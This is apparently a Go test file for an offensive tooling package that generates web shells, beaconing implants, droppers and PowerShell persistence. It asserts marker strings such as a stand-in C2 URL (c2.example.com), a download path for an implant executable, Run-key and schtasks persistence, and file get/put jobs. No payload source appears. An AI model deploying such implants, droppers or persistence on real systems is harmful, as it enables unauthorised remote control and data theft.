package shellpayload

import (
	"strings"
	"testing"
)

// Every web shell template must render with the key substituted, carry the
// kind's file extension, and refuse an unknown kind.
func TestRenderWebshellAllKinds(t *testing.T) {
	for _, kind := range WebshellTypes() {
		src, err := RenderWebshell(kind, "testkey123")
		if err != nil {
			t.Fatalf("render %s: %v", kind, err)
		}
		if !strings.Contains(src, "testkey123") {
			t.Errorf("%s shell does not embed the key", kind)
		}
		if strings.Contains(src, "__KEY__") {
			t.Errorf("%s shell left the __KEY__ placeholder in", kind)
		}
		if WebshellExt(kind) == "" {
			t.Errorf("%s shell has no file extension", kind)
		}
	}
	if _, err := RenderWebshell("nope", "k"); err == nil {
		t.Error("unknown kind must be refused")
	}
	// An empty key falls back to the default, never to the placeholder.
	src, err := RenderWebshell("php", "")
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(src, "__KEY__") || !strings.Contains(src, DefaultKey) {
		t.Error("empty key must fall back to DefaultKey")
	}
}

// Every implant kind must normalize and render something (payload source or a
// build script), with a filename that carries the generated id.
func TestRenderImplantAllKinds(t *testing.T) {
	for _, a := range ImplantArtifacts() {
		spec, err := NormalizeSpec(ImplantSpec{Kind: a.Kind, OS: a.OS, Arch: "amd64",
			Callback: "https://c2.example.com/api", Sleep: 30})
		if err != nil {
			t.Fatalf("normalize %s: %v", a.Kind, err)
		}
		if spec.ID == "" || spec.Key != DefaultKey || spec.Sleep != 30 {
			t.Errorf("%s: spec defaults not filled (id=%q key=%q sleep=%d)", a.Kind, spec.ID, spec.Key, spec.Sleep)
		}
		build, err := RenderImplant(spec)
		if err != nil {
			t.Fatalf("render %s: %v", a.Kind, err)
		}
		if build.Source == "" && build.LinuxScript == "" && build.WindowsScript == "" {
			t.Errorf("%s: neither payload source nor a build script rendered", a.Kind)
		}
		if !strings.Contains(build.Filename, spec.ID) {
			t.Errorf("%s: filename %q does not carry the implant id", a.Kind, build.Filename)
		}
		if !strings.Contains(build.Filename, "amd64") && a.OS != OSAny && a.OS != OSWindows && a.Kind != "msi" {
			// arch only appears in the templated names that declare it
			if strings.Contains(a.Filename, "{arch}") {
				t.Errorf("%s: filename %q does not carry the arch", a.Kind, build.Filename)
			}
		}
	}
	if _, err := NormalizeSpec(ImplantSpec{Kind: "bogus"}); err == nil {
		t.Error("unknown implant kind must be refused")
	}
}

// The beacon-bearing payloads must speak the same protocol: the callback URL,
// the implant id and the checkin/result paths.
func TestImplantProtocolMarkers(t *testing.T) {
	spec, err := NormalizeSpec(ImplantSpec{Kind: "sh", Callback: "https://c2.example.com/api", ID: "deadbeef", Sleep: 15})
	if err != nil {
		t.Fatal(err)
	}
	build, err := RenderImplant(spec)
	if err != nil {
		t.Fatal(err)
	}
	for _, marker := range []string{"https://c2.example.com/api", "deadbeef", "/checkin", "/result"} {
		if !strings.Contains(build.Source, marker) {
			t.Errorf("sh implant missing protocol marker %q", marker)
		}
	}
}

// The PowerShell dropper must carry its persistence entries (Run key + schtasks).
func TestPS1Persistence(t *testing.T) {
	spec, _ := NormalizeSpec(ImplantSpec{Kind: "ps1", Callback: "https://c2.example.com/api"})
	build, err := RenderImplant(spec)
	if err != nil {
		t.Fatal(err)
	}
	for _, marker := range []string{"CurrentVersion\\Run", "schtasks"} {
		if !strings.Contains(build.Source, marker) {
			t.Errorf("ps1 implant missing persistence marker %q", marker)
		}
	}
}

// NewID must produce unique 16-hex-char ids.
func TestNewID(t *testing.T) {
	seen := map[string]bool{}
	for i := 0; i < 100; i++ {
		id := NewID()
		if len(id) != 16 {
			t.Fatalf("id %q is not 16 chars", id)
		}
		if seen[id] {
			t.Fatalf("duplicate id %q", id)
		}
		seen[id] = true
	}
}

// Every dropper kind must render text carrying the callback URL and implant id.
func TestRenderDroppers(t *testing.T) {
	for _, kind := range DropperTypes() {
		text, err := RenderDropper(kind, "https://c2.example.com/api", "deadbeef", "")
		if err != nil {
			t.Fatalf("dropper %s: %v", kind, err)
		}
		for _, marker := range []string{"https://c2.example.com/api/files/deadbeef.exe", "deadbeef"} {
			if !strings.Contains(text, marker) {
				t.Errorf("dropper %s missing marker %q", kind, marker)
			}
		}
	}
	if _, err := RenderDropper("nope", "https://c2.example.com", "id", ""); err == nil {
		t.Error("unknown dropper kind must be refused")
	}
}

// The v2 implant protocol markers (typed jobs) must stay in the shell and node
// payloads so a text implant can serve get_file/put_file/sleep/die.
func TestTextImplantsHandleTypedJobs(t *testing.T) {
	spec, _ := NormalizeSpec(ImplantSpec{Kind: "sh", Callback: "https://c2.example.com/api"})
	build, _ := RenderImplant(spec)
	for _, marker := range []string{"get_file", "put_file", "sleep", "die"} {
		if !strings.Contains(build.Source, marker) {
			t.Errorf("sh implant missing typed-job marker %q", marker)
		}
	}
	spec2, _ := NormalizeSpec(ImplantSpec{Kind: "js", Callback: "https://c2.example.com/api"})
	build2, _ := RenderImplant(spec2)
	for _, marker := range []string{"get_file", "put_file", "die"} {
		if !strings.Contains(build2.Source, marker) {
			t.Errorf("js implant missing typed-job marker %q", marker)
		}
	}
}
